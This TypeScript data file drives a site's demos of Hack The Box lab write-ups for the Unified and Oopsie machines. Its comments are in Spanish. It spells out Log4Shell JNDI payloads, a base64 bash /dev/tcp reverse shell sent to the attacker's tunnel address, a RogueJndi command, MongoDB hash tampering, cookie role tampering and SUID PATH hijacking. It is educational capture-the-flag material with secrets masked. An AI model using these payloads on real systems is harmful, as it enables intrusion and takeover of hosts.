// Demos vivas de los writeups: la cadena de ataque contada en 4-5 pasos.
// Conceptuales: sin IPs ($TARGET), sin flags y con las credenciales tapadas (███).
// Incluyen los fallos reales de la sección "Mistakes and difficulties" de cada writeup.
// Si la máquina más reciente no tiene demo aquí, se genera una automática con sus técnicas.
export type Line = ["p" | "m" | "o" | "f", string]; // p=comando · m=salida · o=acierto · f=fallo
export interface Step { n: string; name: string; hint: string; lines: Line[] }

export const demos: Record<string, Step[]> = {
  unified: [
    { n: "01", name: "Recon", hint: "Nmap se equivoca; el certificado no", lines: [
      ["p", "nmap -sT -Pn -sCV $TARGET"], ["m", "22/tcp    ssh    OpenSSH 8.2p1"], ["m", "8080/tcp  http   Apache Tomcat → redirige a 8443"],
      ["m", "8443/tcp  ssl/nagios-nsca"], ["f", "✗ nmap adivina mal el servicio del 8443"],
      ["o", "✓ el título y el certificado TLS dicen UniFi Network"], ["o", "✓ versión 6.4.54 en el login → vulnerable a Log4Shell (CVE-2021-44228)"]] },
    { n: "02", name: "Log4Shell", hint: "Un texto en el login que el servidor ejecuta", lines: [
      ["m", "# Log4j no solo guarda el texto del log: interpreta ${jndi:…} y va a buscar un objeto remoto"],
      ["m", "Burp › POST /api/login › el campo \"remember\" acaba en el log"], ["p", "\"remember\": \"${jndi:ldap://$TUN0/test}\""],
      ["p", "sudo tcpdump -i tun0 port 389"], ["o", "✓ el objetivo llama a mi puerto LDAP → es vulnerable"],
      ["m", "# rogue-jndi: un LDAP falso que responde con un objeto Java que ejecuta mi comando"],
      ["p", "\"remember\": \"${jndi:ldap://$TUN0:1389/o=tomcat}\""]] },
    { n: "03", name: "Shell", hint: "Reverse shell en base64 y terminal de verdad", lines: [
      ["m", "# reverse shell: es la víctima la que se conecta a mí, así que el firewall no la frena"],
      ["p", "echo 'bash -c bash -i >&/dev/tcp/$TUN0/4444 0>&1' | base64"],
      ["m", "# en base64 para que > & y los espacios no se rompan al pasar por Java"],
      ["p", "java -jar RogueJndi-1.1.jar --command \"bash -c {echo,███}|{base64,-d}|{bash,-i}\" --hostname $TUN0"],
      ["p", "nc -lvnp 4444"], ["o", "✓ Connection received → whoami: unifi"],
      ["f", "✗ shell en bruto: sin prompt, y un Ctrl+C la mata"],
      ["p", "script /dev/null -c bash"], ["m", "# script abre una pseudo-terminal (pty): prompt y comandos interactivos"],
      ["o", "✓ unifi@unified:/usr/lib/unifi$"]] },
    { n: "04", name: "Escalada", hint: "MongoDB local sin contraseña", lines: [
      ["p", "ps aux | grep mongo"], ["m", "mongod --port 27117 --bind_ip 127.0.0.1"],
      ["m", "# solo escucha en local… pero yo ya estoy dentro"],
      ["p", "mongo --port 27117 ace --eval \"db.admin.find().forEach(printjson);\""], ["m", "\"name\": \"administrator\", \"x_shadow\": \"$6$███\""],
      ["o", "✓ sin autenticación: puedo leer y escribir"], ["m", "# no hace falta crackear el hash: lo cambio por uno mío"],
      ["p", "mkpasswd -m sha-512 ███"], ["p", "db.admin.update({…}, {$set: {\"x_shadow\": \"$6$███\"}})"], ["o", "✓ nModified: 1"]] },
    { n: "05", name: "Root", hint: "La contraseña de root, guardada en el panel", lines: [
      ["m", "login en UniFi como administrator con mi contraseña"], ["m", "Settings › Site › Device Authentication"],
      ["m", "SSH username: root · password: ███"], ["p", "ssh root@$TARGET"], ["o", "✓ root@unified:~#"]] },
  ],
  oopsie: [
    { n: "01", name: "Recon", hint: "Dos puertos y un login escondido", lines: [
      ["p", "htb-scaffolder --name Oopsie --ip $TARGET"], ["m", "22/tcp  ssh   OpenSSH 7.6p1"], ["m", "80/tcp  http  Apache 2.4.29"],
      ["p", "ffuf -u http://$TARGET/FUZZ -w directory-list.txt"], ["f", "✗ el panel de login no aparece en el fuzzing"], ["o", "✓ estaba en el código fuente: /cdn-cgi/login/"]] },
    { n: "02", name: "Acceso", hint: "IDOR y una cookie que controla el cliente", lines: [
      ["m", "login como guest → admin.php?content=accounts&id=2"], ["p", "id=2 → id=1"], ["o", "✓ IDOR: se ve la cuenta de admin sin permiso"],
      ["m", "cookies: user=███  role=guest → role=admin"], ["o", "✓ formulario de subida desbloqueado"], ["f", "✗ subir la shell no basta: hay que pedirla por HTTP"], ["o", "✓ reverse shell como www-data"]] },
    { n: "03", name: "Escalada", hint: "Credenciales en el código y un grupo raro", lines: [
      ["p", "cat /var/www/html/cdn-cgi/login/db.php"], ["m", "mysqli_connect('localhost','robert','███',…)"], ["o", "✓ la contraseña se reutiliza por SSH → robert"],
      ["p", "id"], ["m", "groups=…,bugtracker"], ["p", "find / -group bugtracker 2>/dev/null"], ["m", "-rwsr-xr-- root bugtracker /usr/bin/bugtracker"]] },
    { n: "04", name: "Root", hint: "Un SUID que llama a cat sin ruta absoluta", lines: [
      ["m", "cat: /root/reports/99: No such file or directory"], ["o", "✓ llama a `cat` por nombre → PATH hijacking"],
      ["p", "echo '/bin/sh' > /tmp/cat && chmod +x /tmp/cat"], ["p", "export PATH=/tmp:$PATH && bugtracker"], ["o", "uid=0(root)"],
      ["f", "✗ después, cada `cat` abría otra shell de root: estaba al otro lado de mi propio ataque"]] },
  ],
};

const NAMES = ["Recon", "Acceso", "Escalada", "Root"];
/** Demo automática a partir de las técnicas (para máquinas sin demo escrita a mano). */
export function autoDemo(techniques: string[]): Step[] {
  const t = techniques.length ? techniques : ["Enumeración"];
  return NAMES.map((name, i): Step => {
    const mine = t.filter((_, k) => Math.min(3, Math.floor((k * 4) / t.length)) === i);
    return { n: `0${i + 1}`, name, hint: mine.join(" · ") || "—", lines: mine.length ? mine.map((x): Line => ["o", `✓ ${x}`]) : [["m", "…"]] };
  }).filter((s) => s.hint !== "—");
}
